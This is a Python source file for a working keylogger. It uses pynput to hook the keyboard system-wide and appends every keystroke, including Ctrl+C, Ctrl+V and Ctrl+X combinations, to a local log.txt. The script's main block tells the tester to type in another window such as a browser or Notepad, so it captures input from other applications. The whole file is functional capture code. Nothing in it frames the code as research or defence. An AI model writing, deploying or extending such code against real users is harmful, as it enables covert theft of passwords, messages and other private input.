from pathlib import Path
from pynput.keyboard import Key, KeyCode, Listener


def start_keypen_listener(log_path: Path | str = "log.txt") -> Listener:
    """Start a pynput keyboard listener that appends keystrokes to log_path."""
    target = Path(log_path)
    target.parent.mkdir(parents=True, exist_ok=True)

    ctrl_pressed = False

    # Windows pynput reports Ctrl+C/V/X as ASCII control chars.
    # Other platforms may report the plain letter, so we handle both.
    CTRL_CHAR_MAP = {
        "\x03": "C",   # Ctrl+C (ETX)
        "\x16": "V",   # Ctrl+V (SYN)
        "\x18": "X",   # Ctrl+X (CAN)
    }

    def write_to_file(key):
        nonlocal ctrl_pressed

        # Ctrl key itself: set flag, don't log
        if key in (Key.ctrl_l, Key.ctrl_r):
            ctrl_pressed = True
            return

        # Ctrl + letter combinations
        if ctrl_pressed and isinstance(key, KeyCode):
            char = key.char or ""

            if char in CTRL_CHAR_MAP:
                # Windows: key.char is the control character
                letter = f"[cntrl+{CTRL_CHAR_MAP[char]}]"
            elif char.lower() in ("c", "v", "x"):
                # Linux/macOS: key.char is the letter itself
                letter = f"[cntrl+{char.upper()}]"
            else:
                return

            with target.open("a", encoding="utf-8") as f:
                f.write(letter)
            return

        # Regular keys (Ctrl not held, or special Key objects)
        letter = str(key).replace("'", "")

        if letter == "Key.space":
            letter = " "
        elif letter == "Key.backspace":
            letter = "[BACKSPACE]"
        elif letter == "Key.enter":
            letter = "\n"
        elif letter in (
            "Key.shift",
            "Key.shift_l",
            "Key.shift_r",
            "Key.caps_lock",
        ):
            letter = ""

        with target.open("a", encoding="utf-8") as f:
            f.write(letter)

    def on_release(key):
        nonlocal ctrl_pressed
        if key in (Key.ctrl_l, Key.ctrl_r):
            ctrl_pressed = False

    listener = Listener(on_press=write_to_file, on_release=on_release)
    listener.start()
    return listener


if __name__ == "__main__":
    log_path = Path("log.txt").resolve()
    print(f"Logging to: {log_path}")
    print("Type in ANOTHER window (browser/Notepad) to test Ctrl+C.\n")

    _listener = start_keypen_listener(log_path)
    try:
        _listener.join()
    except KeyboardInterrupt:
        _listener.stop()
        print("Stopped.")